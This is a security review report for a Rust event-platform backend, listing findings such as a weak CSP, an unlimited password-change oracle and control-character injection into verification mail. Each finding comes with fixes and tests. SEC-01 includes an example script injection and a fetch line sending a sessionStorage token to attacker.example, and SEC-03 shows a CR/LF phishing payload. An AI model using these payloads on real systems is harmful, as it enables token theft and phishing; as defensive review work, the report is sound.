# Security Review: Phase 6 WS-D

| Item | Value |
|---|---|
| Commit | `df4b2e0` (branch `main`) |
| Date | 2026-11-14 |
| Reviewer | Opus, fresh context, read-only on source |
| Scope | Whole backend (`src/`, `config/production.yaml`, `migration/` as used), tests (to judge what is already proven), deploy artifacts (`Dockerfile`, `.dockerignore`, `deploy/**`, `deploy/.env.prod.example`, `.env.example`, `.gitignore`, `.github/workflows/ci.yaml`, `deny.toml`) |
| Baselines | Design `docs/SYSTEM_DESIGN.md` section 11 (11.1 to 11.17), with 7.x, 8.1/8.2, 10.4/10.5, 13.x, 14.x; OWASP API Security Top 10 (2023) |
| Method | Code reading of every controller, extractor, service, policy, mailer, worker and the deploy files; Loco 1.3.1 / lettre 0.11.23 source checked where framework behaviour mattered (JWT validation, logger middleware, `secure_headers` presets, mailer logging, header encoding); `cargo audit`, `cargo deny check`; live probes against the prod-like stack (`--profile local`, image `event-platform:1bfef14`, whose app source differs from `df4b2e0` only by one `#[ignore]` benchmark test), with throwaway `@example.com` users verified through Mailpit and one admin made with `task create_admin`. The stack was taken down with `down -v` afterwards. No cargo build/test/clippy was run (the orchestrator runs the gate). |

## Executive summary

The backend is in good shape. No HIGH finding. Authentication tokens are generated from the OS CSPRNG, stored only as SHA-256, single-use and generation-bound; JWTs are HS512 with a fixed algorithm, `exp` and a `tv` revocation counter checked against the database on every request; role and status are read from the database, and every object route goes through a policy in the service layer. BOLA, mass assignment and response over-exposure are covered by dedicated tests, and the spot checks I ran agree with them. The DB role split, the non-root read-only app containers, the edge rate limits and the secret handling in the repo are correct.

Four MEDIUM findings remain. They are defence-in-depth gaps that the design asks for or real weaknesses that need a precondition:

1. The production CSP (Loco `github` preset) allows scripts and connections to any `https:` origin, while design 11.2 accepts `sessionStorage` tokens only together with a strict CSP.
2. `POST /api/v1/me/password` is an unlimited password oracle: no account lockout and only the general 300 r/min edge limit.
3. Control characters are not removed (design 11.5): NUL gives a 500, and CR/LF in a registration name are written into the verification mail that goes to any address the attacker chooses.
4. The health allow-list and the per-IP limits depend on nginx seeing real client addresses. The default allow-list contains the Docker bridge gateway, which is what every client looks like when Docker's userland proxy handles a connection.

Nine LOW and eight INFO items follow. Most are hardening steps: an unauthenticated panic on huge `page` values, query strings and User-Agent in error logs, missing boot checks on secret strength, unbounded Argon2 concurrency, container and network hardening, Postgres accepting non-TLS logins, the TLS cipher list, the publish fan-out quota, and CI supply-chain pinning.

| Severity | Count |
|---|---|
| HIGH | 0 |
| MEDIUM | 4 |
| LOW | 9 |
| INFO | 8 |

## Findings

### SEC-01 (MEDIUM): production CSP and frame/referrer headers are not the strict policy the token-storage decision relies on

- **Category:** design 11.2, 11.7; OWASP API8 (security misconfiguration).
- **Location:** `config/production.yaml:46-48` (`secure_headers: preset: github`, no `overrides`).
- **What is wrong:** every response carries the Loco `github` preset:
  - `content-security-policy: default-src 'self' https:; ... script-src https:; style-src 'self' https: 'unsafe-inline'`;
  - `x-frame-options: sameorigin`, with no `frame-ancestors`;
  - no `Referrer-Policy`;
  - no `Cache-Control` on API responses.

  Design 11.2 chose `sessionStorage` for the access token "kèm CSP chặt" (only with a strict CSP), and the decided frontend is a SPA served by this same Loco process, so it will get these headers. `script-src https:` admits a script from any HTTPS host, and `default-src 'self' https:` (no `connect-src`) lets a script send data to any HTTPS host.
- **Scenario:** any future HTML injection in the SPA (an event description rendered as Markdown, a speaker bio) becomes `<script src="https://attacker.example/x.js">`. The CSP allows the script, and the script runs `fetch("https://attacker.example", {method: "POST", body: sessionStorage.getItem(...)})`, which the CSP also allows. The attacker then holds a 24 h bearer token (and see SEC-02 for turning it into a permanent takeover). Without `Referrer-Policy`, the token-bearing SPA URLs (`/reset-password?token=`, `/verify-email?token=`, `/unsubscribe?token=`) rely only on the browser's default referrer policy.
- **Evidence:** `curl -skD- https://localhost:8443/api/v1/events` showed exactly the headers above (and the same on a 404). The preset text is in `loco-rs-1.3.1/src/controller/middleware/secure_headers.json`. Loco supports `secure_headers.overrides` (`secure_headers.rs:85`).
- **Fix:** add `overrides` in `config/production.yaml`, for example:
  - `Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self'; img-src 'self' data:; style-src 'self'; font-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`. Add the exact asset origins the SPA really needs, and never a bare `https:`.
  - `Referrer-Policy: no-referrer`.
  - `X-Frame-Options: DENY`.
  - `Cross-Origin-Opener-Policy: same-origin`.

  Add `Cache-Control: no-store` to `/api/*` responses (a small `after_routes` layer or nginx `add_header` in the API locations). In the SPA, read the tokens from the URL fragment (`#token=`) rather than the query string (see SEC-06).
- **Proving test:** a request test that loads the production middleware config and asserts that the CSP has `script-src 'self'`, `frame-ancestors 'none'` and no bare `https:` source, that `Referrer-Policy` is `no-referrer`, and that an API GET carries `Cache-Control: no-store`. Add the same header check to `deploy/smoke.sh`.

### SEC-02 (MEDIUM): `POST /api/v1/me/password` is an unlimited password oracle (no lockout, general rate limit only)

- **Category:** design 11.10, 7.3, 7.11; OWASP API2 (broken authentication), API4.
- **Location:** `src/services/identity.rs:466-480` (`change_password`: a wrong `current_password` returns `InvalidCredentials` without touching `failed_login_attempts`/`locked_until`); `deploy/nginx/nginx.conf.template:93-96` (the route falls under `location /`, 300 r/min, burst 50, not the 10 r/min auth zone).
- **What is wrong:** the design's brute-force controls (edge 10 r/min per IP plus the 5-failure lock per account) protect only `/auth/login`. The change-password endpoint checks the same password with no lockout. It also ignores an existing lock, and it allows 30 times the request rate.
- **Scenario:** an attacker who has a stolen access token (see SEC-01, a shared device, or a leaked log) guesses the current password at up to 300 attempts per minute per IP. A hit lets them set a new password. `token_version + 1` then logs the victim out, and the 24 h token theft becomes a permanent account takeover. Each attempt also costs one Argon2 verification (about 50 ms of CPU and 19 MiB), so this is a cheap CPU amplifier for any authenticated user (SEC-08).
- **Evidence:** with a valid token for a test user, 12 sequential and then 50 parallel requests with wrong `current_password` all returned `401`, with no `429`. A normal login right after still succeeded, so the failure counter was untouched. The `tests/requests/me.rs` tests cover the wrong-password answer, not lockout.
- **Fix:**
  - Treat a wrong `current_password` as a failed login. Call the existing atomic `record_failed_login` for `actor.id`.
  - When `locked_until > now()`, return `401 invalid_credentials` without running Argon2 (as `login` does).
  - Add `location = /api/v1/me/password { limit_req zone=auth burst=${PROXY_AUTH_BURST} nodelay; ... }` to the nginx template.
- **Proving test:** five wrong `current_password` calls, then a sixth with the correct password, which must return `401` and leave the password unchanged. `/auth/login` must also be locked for 15 min. A config test or a smoke check that the 7th rapid call returns 429.

### SEC-03 (MEDIUM): control characters are not removed; NUL causes a 500, and CR/LF in a name is written into the verification mail sent to any address

- **Category:** design 11.5 (strip control characters, except newlines in `description`/`bio`), 11.11 (abuse of the registration form to mail third parties); OWASP API6 (unrestricted access to sensitive business flows), API8.
- **Location:**
  - `src/extractors/valid_json.rs:125` (`trimmed` only trims) and every DTO that uses it, e.g. `src/models/users.rs:32-34` (`RegisterParams.name`) and `src/controllers/me.rs` (`UpdateMeParams.name`);
  - `src/mailers/auth/welcome/text.t` and `forgot/text.t` (`Xin chào {{ name }},`).
- **What is wrong:** no input path removes control characters.
  - U+0000 reaches Postgres, which rejects it with an untyped error that becomes `500 internal_server_error` at error level.
  - CR, LF and ESC are stored verbatim and returned in JSON.
  - In the plain-text part of auth mails, the user-chosen name is emitted unescaped.
- **Scenario (unauthenticated):** register `victim@...` with a 100-character name such as `"Lan,\r\n\r\nSECURITY ALERT: confirm at https://phish.example.net/x"`. The platform then sends, from its own SPF/DKIM-aligned domain, a verification mail whose text body starts with the attacker's paragraph. The edge limit (10 r/min per IP) and the 60 s per-address cooldown only slow this down, and `resend-verification` repeats it every 60 s. A raw NUL in any free-text field (`name`, `title`, `description`, `bio`, `reason`, `note`) gives a 500 and an ERROR log line on demand.
- **Evidence:**
  - `PATCH /api/v1/me {"name":"ab\u0000cd"}` returned `500`.
  - `{"name":"Sec\u001b[31mRed\r\nInjected: x"}` returned `200` and echoed the control characters.
  - Registering a throwaway `@example.com` address with the CR/LF name above put the attacker's line into the Mailpit text body, before the real greeting text.
  - Header injection is **not** possible: lettre 0.11.23 encodes CR/LF in header values (`allowed_char`, `message/header/mod.rs:379`), and the notification subject replaces `\r\n` (`event_notifications.rs`).
- **Fix:**
  - Add serde helpers next to `trimmed`:
    - `single_line` removes every `char::is_control()` (and could also reject the bidi overrides U+202A to U+202E and U+2066 to U+2069). Use it for name, title, headline, venue, labels, expertise items, reason and note.
    - `multi_line` keeps `\n` (normalising `\r\n`) and removes other controls. Use it for description, bio and motivation.
    - Both reject `\0` with `validation_failed`.
  - Apply them to every request DTO.
  - Optionally, do not echo `name` in mails sent to an unverified address (verification mail): greet generically.
- **Proving test:** NUL in each free-text field gives `400 validation_failed`, not 500. A registration name containing CR/LF/ESC is stored without them. The verification mail text contains no line that the name introduced.

### SEC-04 (MEDIUM): the health allow-list and per-IP rate limits fail open when the proxy does not see real client addresses; the default CIDR contains the Docker gateway

- **Category:** design 11.10, 11.17 (health endpoints only for LB/internal network); OWASP API8, API4.
- **Location:**
  - `deploy/nginx/nginx.conf.template:80-85` (health location: `allow 127.0.0.0/8; allow ${PROXY_HEALTH_ALLOW_CIDR};`, no `limit_req`);
  - `deploy/nginx/Dockerfile:14` and `deploy/docker-compose.prod.yml:179` (default `172.16.0.0/12`);
  - `deploy/docker-compose.prod.yml:180-182` (ports published without an address family, on a network without IPv6).
- **What is wrong:** the edge controls key on `$remote_addr`. Whenever Docker's userland proxy (`docker-proxy`) carries the connection, `$remote_addr` becomes the bridge gateway (here `172.20.0.1`). That happens on Docker Desktop, with `"iptables": false`, and for IPv6 clients reaching a published port when the compose network has no IPv6. The gateway is inside the default allow CIDR. All of the in-stack health checks already run inside the containers over loopback (`api` and `proxy` healthchecks), so the CIDR is not needed by default.
- **Scenario:** on a dual-stack VM, every IPv6 client appears as `172.x.0.1`:
  - `/_ping`, `/_health` and `/_readiness` become public. Readiness pings the DB and queue and has no rate limit.
  - All IPv6 clients share one 10 r/min auth bucket and one 300 r/min API bucket. One attacker sending 10 requests per minute denies login, register and reset to every IPv6 user.
- **Evidence:**
  - From the Windows host, `/_ping`, `/_health` and `/_readiness` through `https://localhost:8443` all returned `200`.
  - The proxy access log recorded them as `172.20.0.1 ... "GET /_health" 200`.
  - `docker network inspect`: subnet `172.20.0.0/16`, gateway `172.20.0.1`, `EnableIPv6=false`.
  - The WS-C report handed this over as point 2. The uncommitted working tree adds an operator checklist line for it; the repo-side defaults are still open.
- **Fix:**
  - Default `PROXY_HEALTH_ALLOW_CIDR` to nothing, so only loopback is allowed: make the `allow` line conditional, or default it to `127.0.0.1/32`. An external LB range then becomes an explicit opt-in.
  - Add `limit_req zone=api` to the health location.
  - Publish the ports with an explicit IPv4 bind (the default `PROXY_BIND_ADDR` already does locally; document `0.0.0.0` vs `[::]`), or enable IPv6 on the compose network so that DNAT keeps the source address.
  - Document `"userland-proxy": false` as the recommended daemon setting.
- **Proving test:** a smoke or release check that requests `/_ping` from outside the proxy container and expects `403` with the default config, while the `proxy` and `api` healthchecks stay green.

### SEC-05 (LOW): an unauthenticated huge `page` value panics the request (500, non-JSON stderr)

- **Category:** design 8.1 (pagination), 11.5; OWASP API4.
- **Location:** `src/extractors/listing.rs:58-59` (`page` has only `min = 1`); the panic is in `sea-query-sqlx-0.9.1/src/sqlx_postgres.rs:55` (`u64` to `i64` `unwrap`) via `services::fetch_page`.
- **What is wrong:** `page = 9223372036854775807` (or `u64::MAX`) makes the offset overflow `i64`. sea-query panics; `catch_panic` turns the panic into a 500, and the panic hook writes plain-text lines to stderr.
- **Evidence:** `GET /api/v1/events?page=18446744073709551615&page_size=100` returned `500`. The api log had `server_panic ... TryFromIntError` plus three non-JSON lines (`thread 'tokio-rt-worker' panicked at ...`). `page=92233720368547758` gave `200` with an empty page.
- **Fix:** bound `page` so that `(page - 1) * page_size` fits in `i64`, for example `range(min = 1, max = 1_000_000)`, and report `validation_failed`.
- **Proving test:** `page=9223372036854775807` on `/api/v1/events` returns `400 validation_failed` (field `page`), with no panic.

### SEC-06 (LOW): full query strings and User-Agent are written to the logs on every 4xx, at ERROR level

- **Category:** design 11.13 (no tokens, links with tokens or query strings in logs); OWASP API8.
- **Location:** `config/production.yaml:65-66` (Loco `logger` middleware). The span records `http.uri = request.uri()` (path and query) and `http.user_agent` (`loco-rs-1.3.1/src/controller/middleware/logger.rs`), and Loco logs every `controller_error` at ERROR inside that span.
- **What is wrong:** nginx strips the query string from its own logs, but the app logs it, with the User-Agent, for every 4xx and 5xx. No API endpoint takes a token in the query today: tokens travel in POST bodies, which is correct. But the decided SPA will be served by this process, and the email links put tokens in its query strings (`/reset-password?token=`, `/verify-email?token=`, `/unsubscribe?token=`). Any error-level event in such a request will log the token. Logging 4xx at ERROR also lets any client generate unlimited ERROR lines (about 1.4 KB each) and trigger alert noise.
- **Evidence:**
  - `GET /api/v1/events?page=abc&token=SECREVLEAK2`, `GET /api/v1/me?token=SECREVLEAK3` and `GET /api/v1/events/not-a-uuid?token=SECREVLEAK4` each produced JSON ERROR lines containing the marker in `http.uri`, and `http.user_agent` too.
  - A request to the unknown path `/reset-password?token=SECREVLEAK1` returned a bodyless 404 and logged nothing.
  - An invalid bearer token was never logged.
- **Fix:**
  - Put frontend tokens in the URL fragment (`${FRONTEND_URL}/reset-password#token=...`). The browser never sends a fragment to any server or in a `Referer`.
  - Replace Loco's `logger` layer with an app `TraceLayer` whose span records `uri.path()` only and no User-Agent. Wire it through `Hooks::middlewares` with `MiddlewareStackExt`, and disable `logger` in config.
  - Optionally, downgrade expected 4xx to `info`/`warn` in an app error layer.
- **Proving test:** a request test that captures tracing output for `GET /api/v1/events?page=abc&token=MARKER` (400) and asserts that `MARKER` and the User-Agent are absent. A mailer test that asserts the auth links use `#token=`.

### SEC-07 (LOW): no boot-time check on secret strength or frontend URL scheme in production

- **Category:** design 11.2 (`JWT_SECRET` at least 64 random bytes), 11.12, 11.9; OWASP API8.
- **Location:** `src/app.rs:59-67` (`after_context` runs only the transport check and `AppSettings::from_config`); `src/settings.rs:67` (`MIN_UNSUBSCRIBE_SECRET_LEN = 16`, while `.env.prod.example` asks for at least 32 bytes).
- **What is wrong:** nothing rejects a short or low-entropy `JWT_SECRET`. Loco only requires valid base64, and `doctor` checks only the session secret. An `http://` `FRONTEND_URL` (reset and verify links sent in clear) and a `FRONTEND_ORIGIN` of `*` (CORS wildcard, forbidden by 11.9) are also accepted silently.
- **Scenario:** an operator sets `JWT_SECRET=$(openssl rand -base64 12)` or a memorable value. Tokens can then be forged offline (the HS512 verification is public), giving an `admin` session for any `pid`. The `pid` of admins and speakers appears in public views (`speaker.id`, `reviewed_by.id`).
- **Fix:** in `after_context`, for `Environment::Production`, decode the JWT secret and require at least 64 bytes. Require `unsubscribe_token_secret` to be at least 32 bytes, `frontend_url` to start with `https://`, and every CORS origin to be an `https://` origin and not `*`. Fail the boot with a message that does not include the values.
- **Proving test:** unit tests in the style of `transport.rs`, one per rule: a short JWT secret, a short unsubscribe secret, an `http://` URL and a `*` origin are each refused in production and accepted in test.

### SEC-08 (LOW): Argon2 work has no concurrency bound, and the containers have no memory or PID limits

- **Category:** design 7.6, 11.10; OWASP API4.
- **Location:** `src/services/identity.rs:48-58` (`spawn_blocking` per hash and verify); `deploy/docker-compose.prod.yml:19-25`, `52`, `169` (no `mem_limit`, `pids_limit` or `cpus`).
- **What is wrong:** each Argon2id call uses 19 MiB and about 50 ms of CPU, and the call runs on Tokio's blocking pool (up to 512 threads). The edge limits are per IP, so a distributed flood of `login`/`register`/`reset-password` (5-request burst per IP) or authenticated bursts on `/me/password` (50 per IP, see SEC-02) can run hundreds of hashes at once. The host memory is shared with Postgres. I did not reproduce a memory spike: `docker stats` sampling was too coarse; 50 parallel calls finished within a sample. So this is analysis only.
- **Fix:** guard `hash_blocking`/`verify_blocking` with a process-wide `tokio::sync::Semaphore` sized to about 2 x CPU. On a wait longer than a few seconds, return `503` with `Retry-After`. Set `mem_limit` and `pids_limit` for `api`, `worker` and `proxy`, and reserve memory for `postgres`.
- **Proving test:** a unit test where N+1 concurrent hash calls with N permits see the last one wait or get a 503. Compose config review for the limits.

### SEC-09 (LOW): proxy and Postgres containers are not hardened, and one flat network lets the edge reach the database

- **Category:** design 11.15, 14.1; OWASP API8.
- **Location:** `deploy/docker-compose.prod.yml:52-73` (`postgres`), `:169-188` (`proxy`); all services share `event-platform-prod_default`.
- **What is wrong:**
  - Only `api`, `worker` and `migrate` get `cap_drop: [ALL]`, `no-new-privileges` and `read_only`. The internet-facing nginx runs its master process as root with default capabilities and a writable root filesystem, and so does Postgres.
  - With a single network, a compromise of nginx gives direct TCP access to `postgres:5432` (which accepts password logins, including the superuser, see SEC-10) and to `mailpit`.
- **Evidence:** `docker inspect` showed `proxy`/`postgres`/`mailpit` with `CapDrop=[]`, `SecurityOpt=[]`, `ReadonlyRootfs=false` and `Memory=0`. From inside `proxy`, `nc -z postgres 5432` and `nc -z mailpit 1025` both succeeded.
- **Fix:**
  - Use two networks: `edge` (proxy, api) and `backend` (api, worker, postgres, mailpit, migrate, db-grants).
  - On `proxy`: `no-new-privileges`, `cap_drop: [ALL]` plus `cap_add: [CHOWN, SETUID, SETGID, NET_BIND_SERVICE]`, and `read_only` with tmpfs for `/var/cache/nginx`, `/var/run` and `/etc/nginx/conf.d` (the template is rendered at start), plus the cert directory.
  - On `postgres`: `no-new-privileges`, and drop the capabilities it does not need.
- **Proving test:** `docker compose exec proxy nc -z postgres 5432` fails, and the stack is still healthy and passes smoke.

### SEC-10 (LOW): Postgres accepts non-TLS logins, including the superuser over TCP

- **Category:** design 11.14, 11.15; OWASP API8.
- **Location:** `deploy/postgres/entrypoint-tls.sh:13` (enables `ssl=on` but leaves the stock `pg_hba.conf`: `host all all all scram-sha-256`).
- **What is wrong:** TLS is only requested by the client (`sslmode=require` in the URLs). The server also accepts cleartext connections, and the `db_admin` superuser may log in from any address on the network.
- **Evidence:** from the Postgres container, `psql "host=postgres sslmode=disable user=app_runtime ..."` connected, and `pg_stat_ssl.ssl` was `f`.
- **Fix:** at first init, write a `pg_hba.conf` with:
  - `local all all scram-sha-256` (or `peer`);
  - `hostssl <db> app_owner,app_runtime,app_queue 0.0.0.0/0 scram-sha-256`;
  - `hostnossl all all 0.0.0.0/0 reject`;
  - no TCP rule for the superuser.
- **Proving test:** `sslmode=disable` as `app_runtime` and any TCP login as the superuser are rejected; the app and the `release.sh` flow still work.

### SEC-11 (LOW): the TLS 1.2 cipher list allows non-forward-secret CBC suites

- **Category:** design 11.14; OWASP API8.
- **Location:** `deploy/nginx/nginx.conf.template:47` (`ssl_protocols TLSv1.2 TLSv1.3;`, no `ssl_ciphers`).
- **Evidence:** inside the proxy, `openssl s_client -tls1_2 -cipher AES128-SHA` negotiated `AES128-SHA` (RSA key exchange, no forward secrecy). `DES-CBC3-SHA` was refused.
- **Fix:** use Mozilla "intermediate": `ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305; ssl_prefer_server_ciphers off;`.
- **Proving test:** the same `s_client` probe fails for `AES128-SHA` and `ECDHE-RSA-AES128-SHA` and succeeds for an ECDHE-GCM suite.

### SEC-12 (LOW): publish fan-out has no per-speaker quota

- **Category:** OWASP API6 (sensitive business flows); design 10.5, 10.11.
- **Location:** `src/services/events.rs:546` (`publish`), `src/services/outbox.rs` (fan-out to every opted-in, verified, active user).
- **What is wrong:** an approved speaker can create and publish events without limit (300 r/min per IP at the edge). Each publish mails every subscriber. The global sender limit (10 per second) then serves this backlog before legitimate notifications, and the volume burns SES quota and sender reputation. The precondition is a speaker account, which an admin vets and can revoke, hence LOW.
- **Fix:** a per-speaker publish quota (for example N publishes per 24 h, admins exempt), returned as `429` or `409` with a stable code. Add an `ops_report` threshold on outbox recipients per hour.
- **Proving test:** the (N+1)-th publish by the same speaker within the window is refused and writes no outbox row.

### SEC-13 (LOW): CI supply chain is not pinned and images are not scanned

- **Category:** design 11.16; OWASP API8, API10.
- **Location:** `.github/workflows/ci.yaml` (`actions/checkout@v4`, `dtolnay/rust-toolchain@1.95.0`, `Swatinem/rust-cache@v2`, `taiki-e/install-action@v2` at mutable tags; tool versions not pinned). There is no container scan, although 11.16 calls for Trivy or a registry scan.
- **Fix:** pin third-party actions by commit SHA, with Dependabot for `github-actions`, and pin the `cargo-audit`/`cargo-deny` versions. Add a job that builds the image and runs `trivy image --exit-code 1 --severity HIGH,CRITICAL` (or grype). `cargo audit` and `cargo deny check` are clean today (see Verified controls).
- **Proving test:** the CI run shows the scan step, and a known-vulnerable base image fails it.

### SEC-14 (INFO): a preflight from a disallowed origin returns 200 without `access-control-allow-origin`

`OPTIONS /api/v1/events` with `Origin: https://evil.example.com` returned `200` with `allow-methods`/`allow-headers` but no `allow-origin`, so browsers block the real request. This is harmless and is tower-http behaviour. No action needed (WS-C point 3).

### SEC-15 (INFO): the HTTP to HTTPS redirect echoes the client's `Host`

`deploy/nginx/nginx.conf.template:36` returns `https://$host:...`. `curl -H 'Host: evil.example.com' http://localhost:8080/x` gave `Location: https://evil.example.com:8443/x`. Only the requester can set its own Host, so this is not an open redirect for third parties. Once the real domain is known, prefer a fixed `server_name <domain>` with `return 301 https://<domain>$request_uri`, plus a default server that closes the connection (`return 444`).

### SEC-16 (INFO): small timing differences remain on register, forgot and resend

Login is balanced: a dummy Argon2 runs for an unknown email and for a locked account. `register` hashes before the lookup. For an existing, eligible account, `forgot-password`/`resend-verification` and `register` still do a few extra writes and an enqueue, a few milliseconds more. Only the first request per 60 s differs (cooldown), and the edge limit (10 r/min per IP) bounds sampling, so I accept this residual. The identical bodies are proven by `tc_auth_05_*` tests.

### SEC-17 (INFO): unsubscribe tokens are deterministic and never expire

This follows design 10.6. The token is an HMAC over `pid:type`, checked in constant time (`unsubscribe_tokens.rs`). A leaked mail allows only unsubscribing, and rotating `UNSUBSCRIBE_TOKEN_SECRET` revokes all tokens. No action needed.

### SEC-18 (INFO): squatting an unverified registration carries attacker choices over

Anyone can register a victim's address first (no mail goes to the victim if they register later; the 202 is identical) and choose the `name` and the `event_published` opt-in. When the victim recovers through `forgot-password`/`reset-password`, `email_verified_at` is set, but the attacker-chosen name and opt-in remain, so the opt-in consent was never given by the owner. Suggestion: when a reset verifies a never-verified account, reset `name` to require confirmation and drop preferences whose `consented_at` predates verification. Alternatively, record signup opt-in only at verification time.

### SEC-19 (INFO): framework log lines outside the app's control

These are known caveats, listed for completeness:
- Loco `send_now` logs `mailer error` with the lettre error text, which may contain the recipient.
- `email_building_error` logs `err.detail` (Debug).
- Panics print non-JSON lines (see SEC-05).
- `press ctrl-c again` at shutdown (WS-B m10).

The log pipeline must tolerate non-JSON lines, and log access must be restricted as for PII.

### SEC-20 (INFO): `sslmode=require` does not authenticate the database server

`require` encrypts but does not verify the certificate, so an attacker on the Docker or VPC network could intercept the connection (the local Postgres certificate is self-signed and is regenerated only when missing). This matches design 11.14 for the MVP. With managed Postgres, use `verify-full` with the provider CA (see Operator actions).

### SEC-21 (INFO): the production binary carries generator and CLI subcommands

`Cargo.toml` enables `generators` and `cli` for the single binary, so `event_platform-cli generate ...` exists in the image. The container is read-only and non-root, and only someone with `docker exec` can run it, so the exposure is negligible. Consider a production feature set without `generators` when convenient.

## Verified controls

| Area | What I checked | Evidence |
|---|---|---|
| JWT (11.2, 7.3, 7.4) | HS512 fixed; `alg` mismatch, bad signature, `aud` and expired tokens rejected; claims `pid`, `exp`, `tv`; `tv` compared with `users.token_version` on every request; suspended users get 403; role and status read from DB; only `Authorization: Bearer` (no query or cookie location) | `loco-rs-1.3.1/src/auth/jwt.rs` `validate`; `src/extractors/current_user.rs`; `src/models/users.rs` `generate_jwt`; tests `tests/requests/jwt.rs` (alg none, tampering, expiry, deleted user, suspension); live: a bad token gives 401 and is not logged |
| Revocation (7.11) | `token_version + 1` on reset, change password, logout-all, suspend, revoke speaker | `identity.rs` `reset_password`/`change_password`/`logout_all`/`suspend_in_tx`; `tc_auth_03_*`, `logout_all_revokes_every_token` |
| One-time auth tokens (7.5, 7.7, 11.11) | 32 bytes from `OsRng`, base64url (43 chars); stored only as SHA-256 hex; issued in the worker at send time; generation-bound; single use; TTL 24 h / 30 min re-checked on the locked row; masked `Debug`; POST body only | `src/services/tokens.rs`, `identity.rs` `verify_email`/`reset_password`, `workers/auth_email.rs`; `tests/security/payload.rs` (no token in queue, users table or logs) |
| Enumeration and lockout (11.1, 11.10) | Identical 202 bodies for register, resend and forgot; login: dummy Argon2 for an unknown email and a locked account, one 401 code for all three cases, atomic 5-failure / 15-minute lock, reset clears the lock; the unverified 403 only after a correct password | `identity.rs` `login`, `record_failed_login`; tests `tc_auth_02/05`, `login_failures_are_indistinguishable` |
| Password hashing (11.1, 7.6) | Argon2id via `loco_rs::hash` (`m=19456,t=2,p=1`), length 12 to 128, off the async runtime | `identity.rs:48-58`; V11 timing in `docs/load-test-report.md` §3 |
| BOLA (11.4) | Every `{id}` route loads the row and calls a policy in the service; "mine" queries filter by `user_id` in SQL; draft or foreign gives 404 where existence must not leak, 403 where the viewer may see the resource; ex-speaker write gives 403, read gives 404 (7.10); policies re-read on locked rows (7.10.1) | `authz/policies.rs`; `services/{events,registrations,speakers}.rs`; `tests/security/{events,registrations,speakers}.rs` |
| Function-level authz (API5) | All `/api/v1/admin/*` handlers take `RequireAdmin` and the services re-check; no admin creation or suspension of admins via API; plain user gets 403 on admin routes | `grep RequireAdmin src/controllers/admin_*.rs`; live: `GET /admin/users` as a user gave 403; `require_admin_allows_admins_only` |
| Mass assignment and over-exposure (API3) | DTOs list only writable fields (serde ignores `role`, `status`, `speaker_id` for non-admins, `registered_count`, ...); views never carry numeric ids, hashes, `api_key`, tokens or lockout counters; attendee email admin-only; `online_url` only for managers and `registered` viewers, never in lists or mails | `views/*.rs`; live: `PATCH /me` with `role`/`email`/`status` changed only `name`; `tests/security/*` "privileged_fields_*", "views_carry_no_secrets_*", `online_url_never_leaks_in_a_list`, `attendee_email_is_visible_to_admins_only` |
| Injection (11.6) | All SQL bound; `ILIKE` patterns escaped with constant `ESCAPE chr(92)`; sort columns from enums | `extractors/listing.rs` `ilike_pattern`; raw SQL uses `Statement::from_sql_and_values` |
| Input limits (11.5, API4) | Body 1 MB at the proxy and the app (live `413`); field lengths on every DTO; `page_size` 1 to 100; `q` 2 to 100; unsubscribe token at most 512 chars; links at most 5, https only; preferences list rejects duplicates and unknown types | live probes; DTO attributes (SEC-03/SEC-05 are the gaps) |
| Error handling (11.13, 12) | 500 bodies generic; DB errors keep only SQLSTATE and constraint name (no row values); `validator` `value` params dropped; fallback disabled (404 with empty body) | `src/errors.rs`; live: 500 body `{"error":"internal_server_error",...}` |
| Mail safety (10.6, 11.7) | HTML parts use explicit `| escape_html`; subject CR/LF flattened; lettre encodes CR/LF in headers; links built from `FRONTEND_URL` config, never from `Host`; no `online_url` in mails; `Mailer::mail*` (queued rendered mail) never used | `src/mailers/*`; `lettre-0.11.23/src/message/header/mod.rs:379` |
| Queue payloads (11.13) | `AuthEmailArgs {user_id, kind, generation}`, `OutboxDispatchArgs {outbox_event_id}`, `SendEmailArgs {email_notification_id}`: ids only | `src/workers/*.rs`; `tests/security/notifications.rs` |
| SSRF / unsafe consumption (API7, API10) | The app makes no outbound HTTP (`reqwest` is a dev-dependency); user URLs are stored and returned, never fetched; SMTP is the only external call | `Cargo.toml`, grep of `src/` |
| Open redirect | No redirect endpoints in the app | route list (below) |
| Inventory (API9) | `api routes` in the prod image lists exactly the 45 design endpoints plus `/_ping`, `/_health`, `/_readiness`; starter `/api/auth/*` routes removed | live `docker compose run api routes`; `starter_and_magic_link_routes_are_removed` |
| CORS (11.9) | Only `FRONTEND_ORIGIN`; credentials off; methods, headers and expose list as in the design | `config/production.yaml:49-56`; live (SEC-14) |
| Headers / proxy (11.7, 11.14) | HSTS from the proxy only (`max-age=15552000; includeSubDomains`); `nosniff`; `Server: nginx` with no version; no `X-Powered-By` (`ident: ""`); TLS 1.0/1.1 refused (WS-A); HTTP gives 301; nginx access log has no query string or headers; `limit_req_log_level info` | live headers; `nginx.conf.template` |
| Edge rate limits (11.10) | `/api/v1/auth/` 10 r/min burst 5; rest 300 r/min burst 50; keyed on `$binary_remote_addr`; client `X-Forwarded-For` overwritten; path variants (`//api/...`, `%6c`, `..`, trailing slash, case) either fall in the auth zone or 404 in axum | live probes; WS-A evidence (forged XFF does not reset the bucket) |
| Transport guard (11.14) | Production refuses to boot without `sslmode=require|verify-*` or with `MAILER_TLS=none` unless the local-only escape hatch is set | `src/transport.rs` with unit tests |
| Secrets (11.12) | No secret in git (`.env*`, keys, dumps ignored); production config has no default for any secret; compose uses `:?` for each; the image ships only `production.yaml`; `.dockerignore` excludes `.env*`, `deploy/`, `tests/`, `.git/` | `.gitignore`, `Dockerfile:31-33`, `deploy/docker-compose.prod.yml`; review-a evidence |
| DB least privilege (11.15, V7) | `app_runtime` DML only (no DELETE on `users`, `speaker_applications`, `event_registrations`; read-only `seaql_migrations`); `app_queue` confined to schema `loco_queue`; no superuser roles; `PUBLIC` without CREATE | `deploy/postgres/roles.sql`, `harden.sql`; review-a/b live checks |
| App containers | `api`/`worker`/`migrate`: uid 10001, `read_only`, `cap_drop: ALL`, `no-new-privileges`, digest-pinned base images, no published ports | `docker inspect` |
